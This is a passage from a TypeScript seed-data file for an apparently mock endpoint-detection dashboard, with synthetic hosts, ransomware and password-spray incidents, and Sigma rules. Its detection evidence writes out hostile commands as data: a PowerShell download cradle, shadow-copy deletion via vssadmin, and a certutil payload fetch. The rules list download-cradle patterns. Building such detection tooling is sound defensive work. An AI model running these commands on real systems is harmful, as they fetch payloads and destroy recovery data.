/* ============================================================
   Seeded synthetic dataset. Deterministic structure (seeded PRNG),
   realistic domain content, timestamps relative to first load.
   NOTE: every object is shaped like the future API DTO (types.ts).
   ============================================================ */
import type {
  AuditEntry, Detection, DetectionRule, EdrEvent, Endpoint, Enrollment, Ioc,
  Incident, Notification, ProcessNode, Report, ResponseProposal, SavedSearch,
  TIProvider, User,
} from './types'
import { mulberry32, pick, intRange } from './rng'

export const NOW = Date.now()
const MIN = 60_000
const DAY = 86_400_000

/* ---------------- endpoints ---------------- */
export const seedEndpoints: Endpoint[] = [
  { id: 'EP-101', hostname: 'WS-LAB-01', os: 'Windows 11 Pro 23H2', ip: '10.10.20.14', agentVersion: '1.4.2', status: 'online', isolated: false, risk: 78, health: 'attention', cpu: 38, mem: 62, disk: 47, uptimeH: 76, lastHeartbeat: NOW - 12_000, telemetry: 'standard', group: 'Workstations' },
  { id: 'EP-102', hostname: 'WS-LAB-02', os: 'Windows 11 Pro 23H2', ip: '10.10.20.22', agentVersion: '1.4.2', status: 'online', isolated: false, risk: 21, health: 'healthy', cpu: 12, mem: 44, disk: 39, uptimeH: 145, lastHeartbeat: NOW - 9_000, telemetry: 'standard', group: 'Workstations' },
  { id: 'EP-103', hostname: 'SRV-DC-01', os: 'Windows Server 2022', ip: '10.10.10.5', agentVersion: '1.4.1', status: 'online', isolated: false, risk: 55, health: 'attention', cpu: 27, mem: 58, disk: 51, uptimeH: 584, lastHeartbeat: NOW - 14_000, telemetry: 'standard', group: 'Servers' },
  { id: 'EP-104', hostname: 'SRV-FILE-01', os: 'Windows Server 2019', ip: '10.10.10.8', agentVersion: '1.3.9', status: 'online', isolated: false, risk: 18, health: 'healthy', cpu: 19, mem: 51, disk: 77, uptimeH: 291, lastHeartbeat: NOW - 11_000, telemetry: 'standard', group: 'Servers' },
  { id: 'EP-105', hostname: 'WS-LAB-03', os: 'Windows 10 22H2', ip: '10.10.20.31', agentVersion: '1.4.2', status: 'offline', isolated: false, risk: 44, health: 'degraded', cpu: 8, mem: 37, disk: 62, uptimeH: 0, lastHeartbeat: NOW - 132 * MIN, telemetry: 'reduced', group: 'Workstations' },
  { id: 'EP-106', hostname: 'SRV-SQL-01', os: 'Windows Server 2022', ip: '10.10.10.12', agentVersion: '1.4.2', status: 'online', isolated: false, risk: 12, health: 'healthy', cpu: 33, mem: 71, disk: 44, uptimeH: 746, lastHeartbeat: NOW - 8_000, telemetry: 'standard', group: 'Servers' },
  { id: 'EP-107', hostname: 'WS-ENG-07', os: 'Windows 11 Pro 24H2', ip: '10.10.20.51', agentVersion: '1.4.2', status: 'online', isolated: true, risk: 33, health: 'healthy', cpu: 22, mem: 48, disk: 28, uptimeH: 33, lastHeartbeat: NOW - 10_000, telemetry: 'standard', group: 'Workstations' },
  { id: 'EP-108', hostname: 'SRV-WEB-01', os: 'Ubuntu 22.04 LTS', ip: '10.10.30.20', agentVersion: '1.5.0-beta', status: 'online', isolated: false, risk: 27, health: 'healthy', cpu: 44, mem: 66, disk: 58, uptimeH: 222, lastHeartbeat: NOW - 15_000, telemetry: 'standard', group: 'Servers' },
  { id: 'EP-109', hostname: 'WS-LAB-04', os: 'Windows 10 22H2', ip: '10.10.20.44', agentVersion: '1.3.8', status: 'offline', isolated: false, risk: 8, health: 'unknown', cpu: 4, mem: 31, disk: 22, uptimeH: 0, lastHeartbeat: NOW - 2880 * MIN, telemetry: 'reduced', group: 'Workstations' },
  { id: 'EP-110', hostname: 'KIOSK-01', os: 'Windows 10 IoT', ip: '10.10.40.9', agentVersion: '1.4.2', status: 'online', isolated: false, risk: 15, health: 'healthy', cpu: 9, mem: 29, disk: 35, uptimeH: 437, lastHeartbeat: NOW - 12_000, telemetry: 'reduced', group: 'Kiosks' },
]

/* ---------------- detections (current) ---------------- */
function D(
  id: string, title: string, sev: Detection['sev'], confidence: number, status: Detection['status'],
  endpointId: string, mitre: string, technique: string, minAgo: number, ruleId: string,
  description: string, evidence: Detection['evidence'], falsePositives: string,
  steps: string[], incidentId?: string,
): Detection {
  return {
    id, title, sev, confidence, status, endpointId, mitre, technique, ruleId,
    ts: NOW - minAgo * MIN, description, evidence, falsePositives, steps, incidentId,
    timeline: [], notes: [],
  }
}

export const seedDetections: Detection[] = [
  D('DET-1201', 'Periodic beacon-like outbound connections', 'critical', 86, 'new', 'EP-101', 'T1071.001', 'Application Layer Protocol: Web Protocols', 12, 'R-007',
    'WS-LAB-01 initiated outbound HTTPS connections to 185.220.101.47 at a highly regular 60 s cadence over the past 2 hours - consistent with C2 beaconing rather than human browsing.',
    [{ label: 'Destination', value: '185.220.101.47:443', mono: true }, { label: 'Intervals observed', value: '60s ±1.2s (117 samples)' }, { label: 'Jitter', value: '1.9% (typical browsing > 15%)' }, { label: 'Process', value: 'C:\\Users\\svc_backup\\AppData\\Roaming\\rsash.exe', mono: true }, { label: 'Bytes out (2h)', value: '4.1 MB · request size constant 512 B' }],
    'Backup or monitoring software polling a fixed endpoint; scheduled maintenance scripts.',
    ['Isolate host (proposal pending approval)', 'Capture process memory of rsash.exe', 'Block destination at firewall', 'Pivot on file hash across all endpoints'], 'INC-2041'),
  D('DET-1202', 'PowerShell download cradle with encoded command', 'high', 92, 'new', 'EP-101', 'T1059.001', 'Command and Scripting Interpreter: PowerShell', 26, 'R-001',
    'PowerShell executed an encoded command containing a download-string pattern writing an executable to the user temp directory.',
    [{ label: 'Process', value: 'powershell.exe (PID 4821)', mono: true }, { label: 'Parent', value: 'WINWORD.EXE (PID 9904)', mono: true }, { label: 'Command line', value: '-enc SQBFAFgAKABOAGUAdwAtAE8AYgBqAGUAYwB0AA…', mono: true }, { label: 'Decoded (partial)', value: 'IEX (New-Object Net.WebClient).DownloadString(...)', mono: true }, { label: 'User', value: 'CORP\\svc_backup' }],
    'Software installers and admin tooling occasionally use encoded commands.',
    ['Review decoded command', 'Locate and hash written file', 'Check parent Word document origin'], 'INC-2041'),
  D('DET-1203', 'Volume shadow copy deletion via vssadmin', 'critical', 88, 'new', 'EP-101', 'T1490', 'Inhibit System Recovery', 41, 'R-011',
    'vssadmin.exe was used to delete all existing volume shadow copies - a common precursor to destructive ransomware deployment.',
    [{ label: 'Process', value: 'vssadmin.exe (PID 7710)', mono: true }, { label: 'Command', value: 'vssadmin delete shadows /all /quiet', mono: true }, { label: 'Parent', value: 'cmd.exe ← powershell.exe (PID 4821)', mono: true }, { label: 'Shadow copies removed', value: '4' }],
    'Storage maintenance tasks; disk cleanup utilities.',
    ['Treat as pre-ransomware indicator', 'Verify backup integrity offline', 'Isolate before further encryption activity'], 'INC-2041'),
  D('DET-1204', 'LSASS handle access attempt', 'critical', 79, 'new', 'EP-101', 'T1003.001', 'OS Credential Dumping: LSASS Memory', 47, 'R-009',
    'An unsigned process opened a handle to lsass.exe with read/process-memory permissions, a hallmark of credential dumping.',
    [{ label: 'Source process', value: 'C:\\Users\\svc_backup\\AppData\\Roaming\\rsash.exe', mono: true }, { label: 'Target', value: 'lsass.exe (PID 712)', mono: true }, { label: 'Access mask', value: '0x1FFFFF (PROCESS_ALL_ACCESS)', mono: true }, { label: 'Signature', value: 'Unsigned' }],
    'Debugging tools, AV scanners and memory-analysis utilities legitimately touch LSASS.',
    ['Identify tool by hash', 'Check for credential reuse exposure', 'Rotate credentials for logged-on accounts'], 'INC-2041'),
  D('DET-1205', 'Scheduled task persistence created by unsigned binary', 'high', 74, 'in_progress', 'EP-101', 'T1053.005', 'Scheduled Task/Job: Scheduled Task', 58, 'R-004',
    'A scheduled task named \\Microsoft\\Windows\\DiskCleanup\\rsash was registered to execute an unsigned binary in the user profile at logon.',
    [{ label: 'Task path', value: '\\Microsoft\\Windows\\DiskCleanup\\rsash', mono: true }, { label: 'Action', value: 'C:\\Users\\svc_backup\\AppData\\Roaming\\rsash.exe', mono: true }, { label: 'Trigger', value: 'At log on of any user' }, { label: 'Signature', value: 'Unsigned' }],
    'Vendor updaters sometimes self-schedule; names usually match the vendor.',
    ['Export task XML', 'Disable task pending analysis', 'Correlate with file telemetry'], 'INC-2041'),
  D('DET-1206', 'Mass file rename activity in user profile', 'high', 66, 'in_progress', 'EP-101', 'T1486', 'Data Encrypted for Impact', 63, 'R-012',
    '412 files under D:\\Projects were renamed/modified within 90 seconds - an 18× deviation from this endpoint baseline. Consistent with pre-encryption staging.',
    [{ label: 'Scope', value: 'D:\\Projects\\**', mono: true }, { label: 'Rate', value: '412 events / 90s (baseline ~23/90s)' }, { label: 'Extensions', value: '.docx→.docx.tmp, .xlsx→.xlsx.tmp', mono: true }, { label: 'Process', value: 'rsash.exe (PID 8152)', mono: true }],
    'Build systems, sync clients and archive tools cause rename bursts.',
    ['Sample renamed files', 'Confirm encryption signatures', 'Stop at-risk shares'], 'INC-2041'),
  D('DET-1207', 'Registry Run key modification by script interpreter', 'medium', 70, 'contained', 'EP-101', 'T1547.001', 'Boot or Logon Autostart: Registry Run Keys', 71, 'R-005',
    'PowerShell wrote a value to the HKCU Run key pointing to a script in AppData.',
    [{ label: 'Key', value: 'HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run', mono: true }, { label: 'Value', value: 'OneDriveSyncMeta = wscript.exe //B config.vbs', mono: true }, { label: 'Process', value: 'powershell.exe (PID 4821)', mono: true }],
    'Legitimate apps frequently register Run entries (updaters, chat clients).',
    ['Verify script hash and reputation', 'Compare against software inventory']),
  D('DET-1208', 'Password spray against domain accounts', 'high', 81, 'in_progress', 'EP-103', 'T1110.003', 'Brute Force: Password Spraying', 34, 'R-003',
    '46 failed interactive logons across 31 distinct domain accounts from a single source within 12 minutes, then a success against a service account.',
    [{ label: 'Source workstation', value: 'WS-LAB-03 (10.10.20.31)', mono: true }, { label: 'Failed logons', value: '46 across 31 accounts / 12 min' }, { label: 'Successful', value: 'CORP\\svc_reports (risk - investigate)' }, { label: 'Logon type', value: '10 (RemoteInteractive)' }],
    'Misconfigured monitoring agents and expired credentials can mimic sprays.',
    ['Reset svc_reports credentials', 'Block source at perimeter', 'Review MFA coverage'], 'INC-2042'),
  D('DET-1209', 'Security event log cleared', 'high', 83, 'in_progress', 'EP-103', 'T1070.001', 'Indicator Removal: Clear Windows Event Logs', 22, 'R-008',
    'The Windows Security event log was cleared using an account that also appears in the password-spray detection on this host.',
    [{ label: 'Channel', value: 'Security', mono: true }, { label: 'Event', value: '1102 - log cleared', mono: true }, { label: 'Actor', value: 'CORP\\helpdesk_lv (escalated privilege)' }, { label: 'Prior size', value: '214 MB → 0' }],
    'Administrators clear logs during decommissioning and disk pressure.',
    ['Correlate with password spray timeline', 'Interview account owner', 'Review forwarding pipeline'], 'INC-2042'),
  D('DET-1210', 'New local administrator account created', 'high', 77, 'new', 'EP-103', 'T1136.001', 'Create Account: Local Account', 18, 'R-006',
    'A new account backdoor_admin was created and added to the local Administrators group outside the change window.',
    [{ label: 'Account', value: 'backdoor_admin', mono: true }, { label: 'Groups', value: 'Administrators' }, { label: 'Creator', value: 'CORP\\helpdesk_lv' }, { label: 'Time', value: '18 min ago (change window 22:00-04:00)' }],
    'Onboarding automation and break-glass procedures.',
    ['Disable account pending review', 'Check for other unauthorized group changes'], 'INC-2042'),
  D('DET-1211', 'Office application spawned script interpreter', 'high', 72, 'contained', 'EP-107', 'T1566.001', 'Phishing: Spearphishing Attachment', 187, 'R-002',
    'WINWORD.EXE spawned wscript.exe executing a .js file dropped to %TEMP% - classic malicious-document behavior.',
    [{ label: 'Parent', value: 'WINWORD.EXE (PID 2210)', mono: true }, { label: 'Child', value: 'wscript.exe //B invoice_0447.js', mono: true }, { label: 'Dropped file', value: '%TEMP%\\invoice_0447.js', mono: true }, { label: 'User', value: 'CORP\\e.nguyen' }],
    'Corporate macro templates and guided add-ins can launch scripts.',
    ['Quarantine dropped script', 'Trace email in mail gateway', 'Scan endpoint for further drops'], 'INC-2043'),
  D('DET-1212', 'Certutil download to temp directory', 'medium', 61, 'contained', 'EP-107', 'T1105', 'Ingress Tool Transfer', 176, 'R-010',
    'certutil.exe was used with -urlcache to fetch a binary from a non-corporate host, minutes after the macro detection.',
    [{ label: 'Process', value: 'certutil.exe -urlcache -split -f hxxp://cdn-updates-service[.]net/p.bin', mono: true }, { label: 'Written', value: '%TEMP%\\p.bin (48 KB, SHA-256 matches IOC)', mono: true }, { label: 'Parent', value: 'wscript.exe (PID 5512)', mono: true }],
    'Some enterprise agents use certutil for legitimate fetches.',
    ['Block domain at proxy', 'Delete payload', 'Add hash to blocklist'], 'INC-2043'),
  D('DET-1213', 'Unexpected child process of web server', 'medium', 58, 'resolved', 'EP-108', 'T1505.003', 'Server Software Component: Web Shell', 2880, 'R-013',
    'www-data spawned /bin/sh following an HTTP POST to /uploads - consistent with a webshell probe. Subsequent scan found no persistence.',
    [{ label: 'Parent', value: 'nginx (worker)' }, { label: 'Child', value: '/bin/sh -c id', mono: true }, { label: 'HTTP', value: 'POST /uploads/avatar.php 200' }, { label: 'Outcome', value: 'File removed, no persistence found' }],
    'CI/CD scripts occasionally execute shells from web roots.',
    ['Review uploads endpoint auth', 'Confirm patch level'], 'INC-2044'),
  D('DET-1214', 'Outbound connection to listed IOC address', 'high', 90, 'new', 'EP-101', 'T1071', 'Application Layer Protocol', 9, 'R-007',
    'Direct match against the IOC feed: the destination IP is listed by OTX and AbuseIPDB with high confidence as malicious infrastructure.',
    [{ label: 'IOC', value: '185.220.101.47', mono: true }, { label: 'Sources', value: 'OTX (92%), AbuseIPDB (89% confidence)' }, { label: 'First seen by feed', value: '19 days ago' }, { label: 'Local process', value: 'rsash.exe (PID 8152)', mono: true }],
    'CDN and cloud ranges occasionally collide with feed data.',
    ['Pivot on process and hash', 'Add to perimeter blocklist'], 'INC-2041'),
  D('DET-1215', 'Unusual DNS query volume to newly observed domain', 'medium', 52, 'in_progress', 'EP-101', 'T1071.004', 'Application Layer Protocol: DNS', 35, 'R-007',
    '218 TXT-record queries to cdn-updates-service.net within 10 minutes - domain first observed on this network 40 minutes ago.',
    [{ label: 'Domain', value: 'cdn-updates-service.net', mono: true }, { label: 'Query type', value: 'TXT (unusual for update domains)' }, { label: 'Volume', value: '218 queries / 10 min (baseline 0)' }, { label: 'Resolving process', value: 'rsash.exe (PID 8152)', mono: true }],
    'New SaaS rollouts create new domains; TXT storms can be licensing checks.',
    ['Sinkhole domain', 'Correlate with beacon detection'], 'INC-2041'),
  D('DET-1216', 'Executable with double extension written to temp', 'low', 44, 'resolved', 'EP-107', 'T1036.004', 'Masquerading: Double File Extension', 1440, 'R-014',
    'File invoice.pdf.exe written to %TEMP% by the mail client process. Auto-quarantined by local policy.',
    [{ label: 'File', value: '%TEMP%\\invoice.pdf.exe', mono: true }, { label: 'Writer', value: 'OUTLOOK.EXE' }, { label: 'SHA-256', value: '4f8a…c21e (see IOC feed)', mono: true }, { label: 'Action', value: 'Quarantined' }],
    'Some tools legitimately name files this way (installers).',
    ['Confirm with user', 'Check mail gateway verdicts'], 'INC-2043'),
  D('DET-1217', 'USB mass storage with archive copy to user profile', 'low', 35, 'new', 'EP-104', 'none', 'Collection behavior', 312, 'R-016',
    'A 64 GB USB device was mounted and 2.1 GB of documents were copied into a compressed archive within 8 minutes.',
    [{ label: 'Device', value: 'USBSTOR\\Disk&Ven_Kingston', mono: true }, { label: 'Archive', value: 'C:\\Users\\fcastillo\\Documents\\backup_2026.7z', mono: true }, { label: 'Volume', value: '2.1 GB / 8 min' }, { label: 'User', value: 'CORP\\fcastillo' }],
    'Authorized backups and media transfers.',
    ['Confirm with data owner', 'Check DLP policy scope']),
  D('DET-1218', 'Rare service installation by unsigned binary', 'medium', 63, 'new', 'EP-103', 'T1543.003', 'Windows Service', 240, 'R-015',
    'Service SysTelemetrySvc installed pointing to an unsigned binary in ProgramData; binary hash has no prior visibility on the estate.',
    [{ label: 'Service name', value: 'SysTelemetrySvc', mono: true }, { label: 'Binary', value: 'C:\\ProgramData\\stl\\svc.exe', mono: true }, { label: 'Signature', value: 'Unsigned' }, { label: 'Installed by', value: 'CORP\\helpdesk_lv' }],
    'Internal tooling deployments.',
    ['Hash-binary reputation check', 'Correlate with account activity'], 'INC-2042'),
  D('DET-1219', 'Scheduled task modified outside change window', 'low', 41, 'resolved', 'EP-103', 'T1053.003', 'Scheduled Task/Job', 2880, 'R-004',
    'Weekly maintenance task re-registered with a new trigger time outside the approved change window.',
    [{ label: 'Task', value: '\\Custom\\NightlyIndex', mono: true }, { label: 'Change', value: 'Trigger 02:00 → 03:30' }, { label: 'Actor', value: 'CORP\\svc_sched' }],
    'Documented maintenance adjustments.',
    ['Confirm change ticket']),
  D('DET-1220', 'Agent telemetry policy changed', 'low', 20, 'resolved', 'EP-105', 'none', 'Configuration change', 4320, 'R-ADM',
    'Endpoint telemetry profile changed Standard → Reduced by an administrator via the console.',
    [{ label: 'Changed by', value: 'a.chen (analyst)' }, { label: 'From → To', value: 'Standard → Reduced' }, { label: 'Reason (note)', value: 'Investigate CPU spike report' }],
    'Intentional administrative change.',
    ['No action required']),
  D('DET-1221', 'Potential credential-dumping tool binary (YARA)', 'critical', 84, 'new', 'EP-101', 'T1003', 'OS Credential Dumping', 30, 'Y-002',
    'Scheduled YARA sweep matched credential-dumper pack signature on the binary previously identified by behavioral rules.',
    [{ label: 'File', value: 'C:\\Users\\svc_backup\\AppData\\Roaming\\rsash.exe', mono: true }, { label: 'YARA rule', value: 'Y-002_credpack_strings (4 of 4 strings)' }, { label: 'SHA-256', value: '8c12…9f4d (listed in IOC feed)', mono: true }, { label: 'Signed', value: 'No' }],
    'Penetration-testing tools on authorized assessments.',
    ['Quarantine binary (proposal pending)', 'Rotate exposed credentials', 'Hunt hash estate-wide'], 'INC-2041'),
  D('DET-1222', 'Failed logon burst from single workstation', 'medium', 55, 'resolved', 'EP-105', 'T1110.001', 'Brute Force', 8640, 'R-003',
    '28 consecutive failed logons for one account, ending when the user contacted the helpdesk (password expired).',
    [{ label: 'Account', value: 'CORP\\kiosk_user' }, { label: 'Failures', value: '28 / 6 min' }, { label: 'Outcome', value: 'Benign - expired credentials' }],
    'Expired passwords and locked sessions.',
    ['No action required']),
]

/* --- historical (resolved) detections across 7 days, for real chart aggregation --- */
const HIST_TITLES: Record<string, string[]> = {
  critical: ['Suspicious LSASS access attempt', 'Shadow copy deletion attempt blocked', 'Credential dumping signature match'],
  high: ['Suspicious PowerShell encoded command', 'Password spray pattern observed', 'Unsigned service installed', 'Office spawned scripting engine'],
  medium: ['Registry persistence key written', 'Certutil used for download', 'Task modified outside window', 'DNS anomaly to new domain'],
  low: ['Double extension file quarantined', 'USB device with archive copy', 'Telemetry profile changed'],
}
const HIST_RULES: Record<string, string> = { critical: 'R-009', high: 'R-001', medium: 'R-005', low: 'R-014' }
const HIST_MITRE: Record<string, string> = { critical: 'T1003', high: 'T1059', medium: 'T1547', low: 'T1036' }
const histRng = mulberry32(777001)
let histNum = 9100
for (let day = 0; day < 7; day++) {
  for (let i = 0; i < 9; i++) {
    const sev = pick(histRng, ['critical', 'high', 'high', 'medium', 'medium', 'medium', 'low', 'low'] as const)
    const ep = pick(histRng, seedEndpoints.filter((e) => e.id !== 'EP-109'))
    const ts = NOW - day * DAY - intRange(histRng, 20, 1400) * MIN
    histNum += 1
    seedDetections.push({
      id: `DET-${histNum}`,
      title: pick(histRng, HIST_TITLES[sev]),
      sev,
      confidence: intRange(histRng, 40, 95),
      status: histRng() > 0.25 ? 'resolved' : 'false_positive',
      endpointId: ep.id,
      mitre: HIST_MITRE[sev],
      technique: 'Synthetic history',
      ruleId: HIST_RULES[sev],
      ts,
      description: 'Historical detection retained from the seeded 7-day window (synthetic).',
      evidence: [{ label: 'Source', value: 'Seeded history - no live evidence attached' }],
      falsePositives: 'Historical record',
      steps: ['Review if recurs'],
      timeline: [{ ts, who: 'system', text: 'Detection opened (historical seed)', kind: 'open' }, { ts: ts + 30 * MIN, who: 'a.chen', text: 'Reviewed and closed', kind: 'status' }],
      notes: [],
    })
  }
}

/* ensure timelines/notes exist for current detections */
for (const d of seedDetections) {
  if (!d.timeline) d.timeline = [{ ts: d.ts, who: 'system', text: `Detection ${d.id} opened by ${d.ruleId}`, kind: 'open' }]
  if (!d.notes) d.notes = []
}
seedDetections
  .filter((d) => ['DET-1208', 'DET-1209', 'DET-1210'].includes(d.id))
  .forEach((d) => {
    d.timeline.push({ ts: d.ts + 4 * MIN, who: 'a.chen', text: 'Escalated to INC-2042 by correlation engine', kind: 'status' })
    d.notes.push({ who: 'a.chen', ts: d.ts + 5 * MIN, text: 'Source workstation agent is offline - triage scheduled.' })
  })

/* ---------------- incidents ---------------- */
export const seedIncidents: Incident[] = [
  {
    id: 'INC-2041', title: 'Suspected ransomware precursor activity - WS-LAB-01', sev: 'critical', status: 'investigating',
    endpointIds: ['EP-101'], detectionIds: ['DET-1201', 'DET-1202', 'DET-1203', 'DET-1204', 'DET-1205', 'DET-1206', 'DET-1214', 'DET-1215', 'DET-1221'],
    summary: 'A compressed chain on WS-LAB-01: malicious document → encoded PowerShell cradle → unsigned payload (rsash.exe) → scheduled-task persistence → credential-dump attempt → shadow-copy deletion and mass rename. The endpoint has not been isolated pending approval of proposal P-301. Backups verified intact as of 03:00.',
    owner: 't.reyes', opened: NOW - 41 * MIN, updated: NOW - 9 * MIN,
    timeline: [
      { ts: NOW - 63 * MIN, who: 'system', text: 'Detection DET-1206 - mass rename staging observed under D:\\Projects (412 files / 90 s).', kind: 'detect' },
      { ts: NOW - 58 * MIN, who: 'system', text: 'Detection DET-1205 - scheduled task persistence registered by unsigned binary.', kind: 'detect' },
      { ts: NOW - 47 * MIN, who: 'system', text: 'Detection DET-1204 - LSASS handle access by the same unsigned binary.', kind: 'detect' },
      { ts: NOW - 41 * MIN, who: 'system', text: 'Detection DET-1203 - shadow copies deleted via vssadmin. Severity raised to critical; incident opened.', kind: 'detect' },
      { ts: NOW - 30 * MIN, who: 'system', text: 'Detection DET-1221 - YARA rule Y-002 matched the binary (4/4 strings).', kind: 'evidence' },
      { ts: NOW - 26 * MIN, who: 'system', text: 'Detection DET-1202 - PowerShell download cradle executed from WINWORD.EXE.', kind: 'detect' },
      { ts: NOW - 12 * MIN, who: 'system', text: 'Detection DET-1201 - beacon-like cadence to 185.220.101.47 confirmed (117 samples, 1.9% jitter).', kind: 'detect' },
      { ts: NOW - 9 * MIN, who: 't.reyes', text: 'Treating as pre-encryption. Do not reboot the host; capture memory first when isolation is approved.', kind: 'note' },
      { ts: NOW - 8 * MIN, who: 'a.chen', text: 'Proposed host isolation (P-301) and binary quarantine (P-302). Awaiting approval from incident owner.', kind: 'note' },
    ],
    notes: [
      { who: 'a.chen', ts: NOW - 56 * MIN, text: 'Confidence high: 6 independent detections converge on a single unsigned binary within 70 minutes.' },
      { who: 't.reyes', ts: NOW - 9 * MIN, text: 'Scope check complete: rsash.exe hash not present on any other endpoint (estate-wide hunt).' },
    ],
    remediation: [
      { text: 'Approve host isolation (P-301) and capture memory image', done: false },
      { text: 'Quarantine rsash.exe (P-302) and block SHA-256 estate-wide', done: false },
      { text: 'Disable scheduled task \\DiskCleanup\\rsash and remove Run key', done: true },
      { text: 'Reset credentials for CORP\\svc_backup and accounts logged on since T-2h', done: false },
      { text: 'Block 185.220.101.47 and cdn-updates-service.net at perimeter', done: true },
      { text: 'Confirm offline backup restore point and document recovery plan', done: true },
    ],
  },
  {
    id: 'INC-2042', title: 'Password spray and unauthorized account changes - SRV-DC-01', sev: 'high', status: 'investigating',
    endpointIds: ['EP-103'], detectionIds: ['DET-1208', 'DET-1209', 'DET-1210', 'DET-1218'],
    summary: 'Password spray from WS-LAB-03 resulted in a successful logon to a service account. The Security log was subsequently cleared by a helpdesk account, and a new local administrator was created outside the change window. Treating WS-LAB-03 as possibly compromised (agent currently offline).',
    owner: 'a.chen', opened: NOW - 34 * MIN, updated: NOW - 14 * MIN,
    timeline: [
      { ts: NOW - 34 * MIN, who: 'system', text: 'Detection DET-1208 - 46 failed logons across 31 accounts from 10.10.20.31, followed by success on svc_reports.', kind: 'detect' },
      { ts: NOW - 22 * MIN, who: 'system', text: 'Detection DET-1209 - Security log cleared by helpdesk_lv.', kind: 'detect' },
      { ts: NOW - 18 * MIN, who: 'system', text: 'Detection DET-1210 - backdoor_admin added to local Administrators group.', kind: 'detect' },
      { ts: NOW - 15 * MIN, who: 'a.chen', text: 'svc_reports credentials rotated; account temporarily disabled.', kind: 'action' },
      { ts: NOW - 14 * MIN, who: 'a.chen', text: 'Proposed disabling backdoor_admin (P-304).', kind: 'note' },
    ],
    notes: [{ who: 'a.chen', ts: NOW - 12 * MIN, text: 'Escalated to identity team; MFA enforced for all Tier-1 accounts pending review.' }],
    remediation: [
      { text: 'Rotate svc_reports credentials and review its entitlements', done: true },
      { text: 'Disable backdoor_admin and audit group membership changes', done: false },
      { text: 'Physically/logically triage WS-LAB-03 (agent offline)', done: false },
      { text: 'Enable event-log forwarding tamper alerts', done: false },
    ],
  },
  {
    id: 'INC-2043', title: 'Office macro chain downloading payload - WS-ENG-07', sev: 'medium', status: 'contained',
    endpointIds: ['EP-107'], detectionIds: ['DET-1211', 'DET-1212', 'DET-1216'],
    summary: 'User opened a malicious invoice attachment; macro dropped and executed a script which fetched a payload via certutil. Local policy quarantined the double-extension executable; payload hash blocklisted. No lateral movement observed.',
    owner: 'a.chen', opened: NOW - 188 * MIN, updated: NOW - 120 * MIN,
    timeline: [
      { ts: NOW - 188 * MIN, who: 'system', text: 'Detection DET-1211 - WINWORD spawned wscript executing invoice_0447.js.', kind: 'detect' },
      { ts: NOW - 176 * MIN, who: 'system', text: 'Detection DET-1212 - certutil fetched p.bin from cdn-updates-service.net.', kind: 'detect' },
      { ts: NOW - 170 * MIN, who: 'system', text: 'Payload quarantined automatically; hash 4f8a…c21e blocklisted.', kind: 'action' },
      { ts: NOW - 120 * MIN, who: 'a.chen', text: 'Endpoint marked contained; user notified, attachment reported to mail gateway.', kind: 'action' },
    ],
    notes: [{ who: 'a.chen', ts: NOW - 120 * MIN, text: 'Mail gateway rule updated to strip macros from external finance-themed attachments.' }],
    remediation: [
      { text: 'Quarantine dropped payload and block hash', done: true },
      { text: 'Report sender domain to mail gateway', done: true },
      { text: 'Verify no further script activity on endpoint', done: true },
    ],
  },
  {
    id: 'INC-2044', title: 'Web server spawning shell processes - SRV-WEB-01', sev: 'medium', status: 'closed',
    endpointIds: ['EP-108'], detectionIds: ['DET-1213'],
    summary: 'A probe against /uploads caused nginx to spawn /bin/sh. Investigation found no persistence; the uploads endpoint has since required authentication and the incident was closed as a false alarm.',
    owner: 't.reyes', opened: NOW - 2880 * MIN, updated: NOW - 2600 * MIN,
    timeline: [
      { ts: NOW - 2880 * MIN, who: 'system', text: 'Detection DET-1213 - www-data spawned /bin/sh -c id after POST /uploads.', kind: 'detect' },
      { ts: NOW - 2870 * MIN, who: 'system', text: 'Access logs: 3 requests from 203.0.113.77, all 403 after first attempt.', kind: 'evidence' },
      { ts: NOW - 2600 * MIN, who: 't.reyes', text: 'Uploads endpoint authentication enforced; incident closed.', kind: 'action' },
    ],
    notes: [{ who: 't.reyes', ts: NOW - 2600 * MIN, text: 'Closed as attempted-but-failed. Retained for trend analysis.' }],
    remediation: [{ text: 'Enforce authentication on uploads endpoint', done: true }],
  },
]

/* ---------------- detection rules ---------------- */
export const seedRules: DetectionRule[] = [
  { id: 'R-001', name: 'Suspicious PowerShell Download Cradle', format: 'Sigma', sev: 'high', enabled: true, version: 3, hits7d: 14, lastHit: NOW - 26 * MIN, mitre: 'T1059.001', lastValidation: null, content: `title: Suspicious PowerShell Download Cradle\nid: 8f7c1a2e-44b1-4f6d-9a10-2c67e5f1b001\nstatus: stable\ndescription: Detects download-cradle patterns in PowerShell command lines.\nlogsource:\n    product: windows\n    service: powershell\ndetection:\n    sel_cradle:\n        CommandLine|contains:\n            - 'IEX (New-Object Net.WebClient'\n            - '.DownloadString('\n            - '.DownloadFile('\n    sel_encoded:\n        CommandLine|contains: '-enc '\n    condition: 1 of sel_*\ntags:\n    - attack.execution\n    - attack.t1059.001\nfalsepositives:\n    - Administrative scripts using Invoke-Expression\nlevel: high` },
  { id: 'R-002', name: 'Office Application Spawning Script Interpreter', format: 'Sigma', sev: 'high', enabled: true, version: 2, hits7d: 8, lastHit: NOW - 187 * MIN, mitre: 'T1566.001', lastValidation: null, content: `title: Office Application Spawning Script Interpreter\nid: 3c4e9b11-7d20-4a8f-b7c2-91d0a4e5b002\nstatus: stable\nlogsource:\n    product: windows\n    category: process_creation\ndetection:\n    sel_parent:\n        ParentImage|endswith:\n            - '\\\\WINWORD.EXE'\n            - '\\\\EXCEL.EXE'\n            - '\\\\POWERPNT.EXE'\n    sel_child:\n        Image|endswith:\n            - '\\\\wscript.exe'\n            - '\\\\cscript.exe'\n            - '\\\\mshta.exe'\n            - '\\\\powershell.exe'\n    condition: sel_parent and sel_child\ntags:\n    - attack.execution\n    - attack.t1566.001\nfalsepositives:\n    - Corporate macro templates\nlevel: high` },
  { id: 'R-003', name: 'Password Spray - Failed Logon Burst', format: 'Sigma', sev: 'high', enabled: true, version: 4, hits7d: 21, lastHit: NOW - 34 * MIN, mitre: 'T1110.003', lastValidation: null, content: `title: Password Spray - Failed Logon Burst\nid: 5a1f7c33-8e44-4d9e-a2b3-6f0c7d9e1003\nstatus: stable\nlogsource:\n    product: windows\n    service: security\ndetection:\n    sel_fail:\n        EventID: 4625\n    timeframe: 12m\n    condition: sel_fail | count(TargetUserName) by IpAddress > 20\ntags:\n    - attack.credential_access\n    - attack.t1110.003\nfalsepositives:\n    - Expired credentials, misconfigured agents\nlevel: high` },
